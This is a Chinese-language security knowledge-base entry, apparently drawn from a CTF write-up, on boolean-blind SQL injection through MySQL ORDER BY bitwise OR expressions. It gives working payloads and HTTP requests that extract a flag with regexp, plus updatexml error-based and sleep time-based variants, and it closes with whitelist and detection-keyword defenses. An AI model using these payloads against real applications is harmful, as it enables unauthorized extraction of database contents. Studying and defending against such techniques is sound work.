---
id: web-generic-sqli-orderby-bitwise-or-expression-blind
title: ORDER BY 表达式位运算布尔盲注：order by id|1 / id|2 让行序随表达式变化，order by |(select(...)regexp '...')+1 逐字符猜解
type: scenario
domain: web
path: web/generic/sqli
technique: order-by-bitwise-or-expression-boolean-blind
tags:
- sqli
- mysql
- order-by
- bitwise
- boolean-blind
- regexp
- updatexml
- injection
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1286
  verified_at: '2026-12-15T04:56:33+08:00'
  notes: 已对照原文与图03-07核对：select 2|3=3 / 2&3=2、order by id|1 与 id|2 行序差异、updatexml 报错 XPATH '~10.3.15-MariaDB-1'、dir 参数 |2 与 |(select(select flag from level1_flag)regexp '...')+1 构造均与原文一致；原题排序参数与列名细节为原文 fuzz 结论。未本机复跑。
url: /docs/web/generic/sqli/web-generic-sqli-orderby-bitwise-or-expression-blind/
draft: false
kb_aliases:
- order by 位运算注入
- order by id|2
- order by |1 |2 排序注入
- 排序位或盲注
- order by regexp 布尔盲注
- order by updatexml 报错注入
---

## 一句话结论

当用户输入直接拼在 `ORDER BY` 之后（如 `... order by id $dir`、`order by $dir`）且页面按行序回显时，MySQL 位运算「|」可构造布尔 oracle：`order by id|1` 与 `order by id|2` 的行序不同（1,2,3 vs 2,1,3），把 `|(select (select flag from t) regexp '正则')+1` 拼进 ORDER BY 后，正则命中/未命中对应两种不同行序，凭页面差异逐字符正则猜 flag。原文另给出 `order by updatexml(1,concat('~',(select version())),'xxx')` 的报错注入式。

## 原理

- **位运算基础**：`select 2|3` 得 3、`select 2&3` 得 2——MySQL `|`/`&` 是二进制按位或/与（2=10b, 3=11b → 或 11b=3、与 10b=2，原文截图验证）。
- **order by 表达式改变行序**：`select id|2 from student2` 把 id 1,2,3 变成 3,2,3；`order by id|1` 排序键是 1,3,3（顺序仍是 1,2,3），`order by id|2` 排序键是 3,2,3（顺序变成 2,1,3）——同一张表用不同的 `id|N` 输出不同行序。
- **可控位**：排序参数 `$dir` 可以传 `asc`/`desc`（原题 fuzz 得到参数 `dir`，页面确实随 asc/desc 变化），说明模板类似 `order by id $dir`；传 `|2` 变成 `order by id |2`，页面随之改变，证明拼接点可注入表达式。
- **布尔 oracle**：`|(select(select flag from level1_flag)regexp '正则')+1` → `order by id |(<0/1>)+1`：命中时等于 `id|2`，不命中时等于 `id|1`，两种页面输出可直接区分；用 `regexp '^前缀'` 逐字符猜出 flag。
- **报错/时间变体**：`order by updatexml(1,concat('~',(select version())),'xxx')` 直接把版本号带进 XPATH 报错；也可用 `if(condition, sleep(N), ...)`/`if(condition, 1, 2)` 排序键差分做时间或布尔盲注。

## 触发条件

- 应用把 ORDER BY 后（列名或排序方向）的用户输入直接拼接进 SQL，没有列名白名单。
- 页面按排序展示多行数据（行序可见、结果因排序键变化而不同）。
- MySQL 表达式/位运算/函数可在 ORDER BY 中使用。

## 利用步骤

1. fuzz 找排序参数（原文为 `dir`）；试 `asc`/`desc` 确认页面行序变化。
2. 传 `dir=|2`，若行序变化（如 2,1,3）说明可用位运算表达式。
3. 构造 `dir=|(select(select flag from level1_flag)regexp '^<猜测>')+1`：命中与未命中对应两种行序，逐字符枚举（或脚本）。
4. 若不回显行序差异，可换 `order by updatexml(...)` 报错读数据，或用 `order by if(sleep(2),id,1)` 时间盲注。

## PoC

```sql
select 2|3;            -- 3
select 2&3;            -- 2
select * from student2 order by id|1;   -- 行序 1,2,3
select * from student2 order by id|2;   -- 行序 2,1,3
select * from student2 order by updatexml(1,concat('~',(select version())),'xxx');
-- ERROR 1105 (HY000): XPATH syntax error: '~10.3.15-MariaDB-1'
```

```http
GET /level1/index.php?dir=|2 HTTP/1.1
GET /level1/index.php?dir=|(select(select flag from level1_flag)regexp '^flag{')+1 HTTP/1.1
```

## 变体与关联

- **变体**：按位与 `&`、算术表达式、`if(...)` 排序键、时间盲注式 `order by if(condition,sleep(2),1)`；报错式 `order by updatexml/exp/rand`。
- **关联**：[[web-generic-sqli-order-by-union-lexicographic-blind]]（ORDER BY 大小比较盲注）、[[web-generic-sqli-postgresql-order-by-case-order-flip-blind]]（ORDER BY CASE 翻转盲注）、[[web-generic-sqli-order-by-escsql-identifier-context-mismatch]]（ORDER BY 标识符位置注入）。
- **边界**：排序参数被白名单列名校验、页面不回显行序差异或多行同值时失效。

## 检测与防御

- ORDER BY 使用列名白名单映射（不接受任意表达式）；列名不可参数化时用索引/枚举而非拼接。
- 检测：排序参数含 `|`、`&`、`(`、`select`、`regexp`、`updatexml`、`sleep` 等特征；异常长排序参数。
- 关闭详细 SQL 报错，降低报错注入可利用性。
